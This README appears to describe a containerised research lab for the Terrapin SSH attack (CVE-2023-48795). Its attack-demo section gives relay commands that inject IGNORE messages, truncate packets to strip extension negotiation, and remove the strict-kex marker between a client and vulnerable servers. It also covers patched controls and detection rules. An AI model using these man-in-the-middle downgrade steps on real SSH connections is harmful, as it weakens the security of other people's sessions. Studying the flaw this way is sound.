# Terrapin Research

Lab network for comparing SSH implementations from before and after the Terrapin strict key exchange countermeasure (CVE-2023-48795). Container names in this file are the ones Compose creates.

## Network

```
        Docker network tp_net
        10.5.0.0/24  (open bridge)
  +--------+--------+--------+--------+
  |        |        |        |        |
 .30      .20      .11      .10
Client  Attacker  Patched  Vulnerable
                         server    server
```

| Container | Image | Address | Role |
| --- | --- | --- | --- |
| `tp-server` | `tp-server:vulnerable` | `10.5.0.10` | Pre-strict-kex OpenSSH, Dropbear, Gitea 1.21.0, russh 0.40.1 |
| `tp-server-patched` | `tp-server:patched` | `10.5.0.11` | Same services with the strict-kex fixes |
| `tp-attack` | `kalilinux/kali-rolling` | `10.5.0.20` | Tools installed on start. Hostname `tp-attack` |
| `tp-client` | `tp-client:vulnerable` | `10.5.0.30` | Debian Bullseye OpenSSH client and `russh-client` 0.40.1 |

## Prerequisites

- Docker and Docker Compose v2
- `curl`, `git`, `tmux`, `watch`, `less` on the host
- A `LAB_SSH_PASSWORD` value (defaults to `TerrapinTest123!` in Compose; override
  in `.env` if desired)

### Docker permissions

The scripts work either way:

- **Recommended for demo:** temporarily add your user to the `docker` group, or
  run the tmux script with `sudo` so the panes do not prompt for passwords.
- **Without docker group:**
  ```bash
  sudo usermod -aG docker "$USER"
  newgrp docker
  tmux kill-server 2>/dev/null || true   # old tmux panes keep old groups
  ```
  Remove yourself afterward with `sudo gpasswd -d "$USER" docker`.

---

## Quick Start

From the repository root:

```bash
docker compose up -d --build
./demo/server-info.sh
./demo/tmux-layout.sh
```

The tmux layout has two windows:

- **Window 0 `info`**: left = `demo/client-notes.txt`, right = live `server-info.sh`
- **Window 1 `shells`**: 2×2 grid of `tp-client`, `tp-attack`, `tp-server`, `tp-server-patched`

Use `Ctrl-b 0` / `Ctrl-b 1` to switch windows.

### Client smoke test (direct, no attack)

Inside the `tp-client` pane:

```bash
ssh -p 22   lab@10.5.0.10 "hostname; uname -sr"
ssh -p 2222 lab@10.5.0.10 "hostname; uname -sr"
ssh -p 2223 lab@10.5.0.11 "hostname; uname -sr"
ssh -p 2224 git@10.5.0.10
rm -rf /tmp/russh-clone
git clone ssh://git@10.5.0.10:2224/lab/russh-project.git /tmp/russh-clone
```

---

## Reproducible SSH Keys (No Secrets in Git)

Private keys are never committed and never baked into image layers.

1. **`tp-client` entrypoint** (`lab/client-entrypoint.sh`):
   - Generates an ed25519 keypair on first start in `/etc/lab/ssh/id_ed25519`
     if one does not already exist.
   - Publishes only the **public** key to `/shared/pubkeys/tp-client.pub`
     (named volume `lab_pubkeys`).
   - Registers the public key with Gitea on `10.5.0.10` and `10.5.0.11` via
     `/api/v1/user/keys`.
   - Writes `~/.ssh/config` for `10.5.0.10`, `10.5.0.11`, and `10.5.0.20`
     with `IdentitiesOnly yes`.

2. **Server entrypoints** (`lab/entrypoint.sh` → `lab/sync-authorized-keys.sh`):
   - Wait for `/shared/pubkeys/*.pub`.
   - Sync the client public key into `authorized_keys` for OpenSSH, Dropbear,
     and russh-server.
   - Do **not** modify Gitea’s `git` user; Gitea manages that through its API.

### Key lifecycle

| Action | Key behavior |
|---|---|
| `docker restart tp-client` | Same container filesystem; existing key reused |
| `docker compose up -d --build` | New client container; new key generated and registered |
| `docker compose down && docker compose up -d` | New client container; new key generated |
| `docker compose down -v` | Shared volume removed; full clean slate |

> Note: `russh-server` loads `authorized_keys` at startup. If you rebuild only
> `tp-client`, restart the server containers as well so the sync script runs
> again: `docker compose restart target-server target-server-patched`.

---

## Running the Attack Demo

Use the `ATTACKER` pane in window 1 (`/opt/attack`).

Relay listen-port convention on `tp-attack`:

| Listen port | Backend target |
|---|---|
| `2200` | OpenSSH `10.5.0.10:22` |
| `2201` | Dropbear `10.5.0.10:2222` |
| `2202` | russh-server `10.5.0.10:2223` |
| `2203` | Gitea SSH `10.5.0.10:2224` |

### Step 1 — Baseline passthrough

In `tp-attack`:

```bash
python3 relay.py \
  --listen-host 0.0.0.0 --listen-port 2200 \
  --backend-host 10.5.0.10 --backend-port 22 \
  --mode passthrough \
  --log-file /tmp/relay_passthrough.jsonl
```

In `tp-client`:

```bash
ssh -p 2200 lab@10.5.0.20 "hostname; uname -sr"
```

**Expected:** login succeeds; relay log shows `handshake_complete` and no `inject` events.

### Step 2 — RcvIncrease (`inject_ignore` only)

Stop the relay, then in `tp-attack`:

```bash
python3 relay.py \
  --listen-host 0.0.0.0 --listen-port 2200 \
  --backend-host 10.5.0.10 --backend-port 22 \
  --mode inject_ignore --message-count 1 \
  --log-file /tmp/relay_inject.jsonl
```

In `tp-client`:

```bash
ssh -p 2200 -c chacha20-poly1305@openssh.com lab@10.5.0.20 "hostname"
```

**Expected:** ssh fails with `Bad packet length ... Connection corrupted`.

This is **expected and correct**. The injected `SSH_MSG_IGNORE` advances the
client receive sequence number by one. Without a compensating packet deletion,
the next encrypted server packet decrypts with the wrong sequence number.
`[handshake_complete]` in the relay log only means `NEWKEYS` was observed; it
does not mean authentication succeeded.

### Step 3 — Full truncation (compensate + downgrade extensions)

Stop the relay, then in `tp-attack`:

```bash
python3 relay2.py \
  --listen-host 0.0.0.0 --listen-port 2200 \
  --backend-host 10.5.0.10 --backend-port 22 \
  --mode inject_ignore --message-count 1 \
  --full-truncation --auto-calibrate \
  --calibrate-user lab --calibrate-password 'TerrapinTest123!' \
  --log-file /tmp/relay_trunc.jsonl
```

In `tp-client`:

```bash
ssh -vvv -p 2200 -c chacha20-poly1305@openssh.com lab@10.5.0.20 "hostname" 2>&1 \
  | tee /tmp/client_trunc.log \
  | grep -iE 'kex|ext-info|server-sig-algs|strict|seq|NEWKEYS|packet'
```

**Expected:** relay injects one `IGNORE` and drops one server→client encrypted
packet after `NEWKEYS`. Sequence numbers realign, login succeeds, and the client
loses `SSH2_MSG_EXT_INFO` / `server-sig-algs` compared with the passthrough run.
Relay log shows both inject and truncation/drop events.

### Step 4 (optional) — Strip strict-kex

Demonstrates why strict-kex is the countermeasure. In `tp-attack`:

```bash
python3 relay.py \
  --listen-host 0.0.0.0 --listen-port 2202 \
  --backend-host 10.5.0.10 --backend-port 2223 \
  --mode passthrough --strip-strict-kex \
  --log-file /tmp/relay_strip.jsonl
```

In `tp-server-patched`:

```bash
russh-client --target 10.5.0.20:2202 --user lab \
  --password 'TerrapinTest123!' -- echo patched-client-through-relay
```

**Expected:** the patched client offers strict kex; the relay strips the marker
before forwarding to the vulnerable russh-server, which accepts the connection.
Against the patched server without stripping, strict kex prevents the injection.

### Automated trials and logs

If `sshpass` is present in `tp-attack`:

```bash
python3 cli.py \
  --target openssh --server vulnerable \
  --mode inject_ignore --trials 3 \
  --use-sshpass --sshpass-password 'TerrapinTest123!' \
  --cipher chacha20-poly1305@openssh.com \
  --log-dir /tmp/trials

python3 /opt/scripts/aggregate_logs.py /tmp/trials --out /tmp/summary.csv
```

Negative control (patched server):

```bash
python3 /opt/scripts/negative_control.py --help
```

---

## Repository Layout

```text
Dockerfile.client          Client image (entrypoint generates key at start)
Dockerfile.server          Server image (OpenSSH, Dropbear, Gitea, russh)
Dockerfile.attack          Pinned Kali attackbox with attack/ + scripts/ copied
docker-compose.yml         Four containers on tp_net + lab_pubkeys volume

lab/
  client-entrypoint.sh     Client keygen, Gitea API registration, ssh config
  entrypoint.sh            Server supervisor entrypoint; runs key sync
  sync-authorized-keys.sh  Sync /shared/pubkeys/*.pub to SSH/russh daemons
  gitea-seed.sh            Gitea user/repo seed and russh-project push

russh-project/             Target project source seeded into Gitea

attack/                    Relay PoCs and CLI (copied to /opt/attack)
  relay.py                 Simple relay: passthrough, inject_ignore, strip
  relay2.py                Relay with --full-truncation and auto-calibration
  cli.py                   Automated trial runner
  targets.py               Target/port definitions

scripts/                   Analysis and calibration (copied to /opt/scripts)
  aggregate_logs.py
  calibrate_truncation.py
  negative_control.py

detect/                    Detection rules and detector (terrapin_detector.py, .rules)

demo/
  tmux-layout.sh           Two-window Demo Day tmux layout
  server-info.sh           Topology + live container/Gitea status
  preflight.sh             Pre-demo readiness checks
  client-notes.txt         Client test commands (displayed in tmux info window)
  attacker-notes.txt       Attacker test commands (reference / optional pane)
```

---

## Cleanup

```bash
docker compose down -v
tmux kill-session -t terrapin-demo 2>/dev/null || true
rm -rf /tmp/russh-clone /tmp/relay_*.jsonl /tmp/trials /tmp/client_trunc.log
```

`down -v` removes the `lab_pubkeys` named volume and resets keys on the next run.
